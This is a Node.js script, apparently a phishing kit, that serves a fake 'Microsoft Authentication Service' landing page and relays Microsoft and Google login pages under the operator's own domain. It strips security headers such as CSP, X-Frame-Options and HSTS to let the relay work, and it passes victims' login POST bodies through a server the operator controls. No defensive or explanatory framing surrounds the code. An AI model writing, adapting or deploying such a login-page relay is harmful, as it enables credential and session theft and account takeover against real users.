const http = require("http");
const https = require("https");
const fs = require("fs");
const path = require("path");
const url = require("url");

const PORT = process.env.PORT || 80;

// Simple transparent proxy server
const server = http.createServer((req, res) => {
    const { url: requestUrl, method, headers } = req;
    const parsedUrl = url.parse(requestUrl, true);

    console.log(`[${new Date().toISOString()}] ${method} ${requestUrl}`);

    // Handle short URLs - proxy Microsoft login page
    if (parsedUrl.pathname === '/c' || parsedUrl.pathname === '/corp' || parsedUrl.pathname === '/corporate') {
        proxyRequest(req, res, 'https://login.microsoftonline.com/');
        return;
    }

    if (parsedUrl.pathname === '/p' || parsedUrl.pathname === '/personal') {
        proxyRequest(req, res, 'https://login.live.com/');
        return;
    }

    if (parsedUrl.pathname === '/g' || parsedUrl.pathname === '/google') {
        proxyRequest(req, res, 'https://accounts.google.com/');
        return;
    }

    // Serve a simple landing page for root
    if (parsedUrl.pathname === '/') {
        res.writeHead(200, { 'Content-Type': 'text/html' });
        res.end(`
<!DOCTYPE html>
<html>
<head>
    <title>Microsoft Authentication</title>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
</head>
<body>
    <h1>Microsoft Authentication Service</h1>
    <p>Please select your login option:</p>
    <ul>
        <li><a href="/c">Corporate Login</a></li>
        <li><a href="/p">Personal Login</a></li>
        <li><a href="/g">Google Login</a></li>
    </ul>
</body>
</html>
        `);
        return;
    }

    // Default 404
    res.writeHead(404, { 'Content-Type': 'text/html' });
    res.end('<h1>404 Not Found</h1>');
});

function proxyRequest(clientReq, clientRes, targetUrl) {
    console.log(`Proxying request to: ${targetUrl}`);
    
    const targetUrlObj = new URL(targetUrl);
    
    const options = {
        hostname: targetUrlObj.hostname,
        port: targetUrlObj.port || 443,
        path: targetUrlObj.pathname + targetUrlObj.search,
        method: clientReq.method,
        headers: {
            ...clientReq.headers,
            host: targetUrlObj.hostname,
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.5',
            'accept-encoding': 'gzip, deflate, br',
            'connection': 'keep-alive',
            'upgrade-insecure-requests': '1'
        }
    };

    console.log(`Making request to: ${options.hostname}:${options.port}${options.path}`);

    const proxyReq = https.request(options, (proxyRes) => {
        console.log(`Response status: ${proxyRes.statusCode}`);
        
        // Remove security headers that might block proxying
        const responseHeaders = { ...proxyRes.headers };
        delete responseHeaders['content-security-policy'];
        delete responseHeaders['x-frame-options'];
        delete responseHeaders['x-content-type-options'];
        delete responseHeaders['strict-transport-security'];
        
        // Set response headers
        clientRes.writeHead(proxyRes.statusCode, responseHeaders);

        // Pipe the response
        proxyRes.pipe(clientRes);
    });

    proxyReq.on('error', (err) => {
        console.error('Proxy error:', err);
        clientRes.writeHead(500, { 'Content-Type': 'text/html' });
        clientRes.end('<h1>Proxy Error</h1>');
    });

    // Pipe the request body if it exists
    if (clientReq.method === 'POST' || clientReq.method === 'PUT') {
        clientReq.pipe(proxyReq);
    } else {
        proxyReq.end();
    }
}

server.listen(PORT, () => {
    console.log(`Transparent Proxy Server running on port ${PORT}`);
    console.log('Proxying Microsoft login pages under our domain');
});

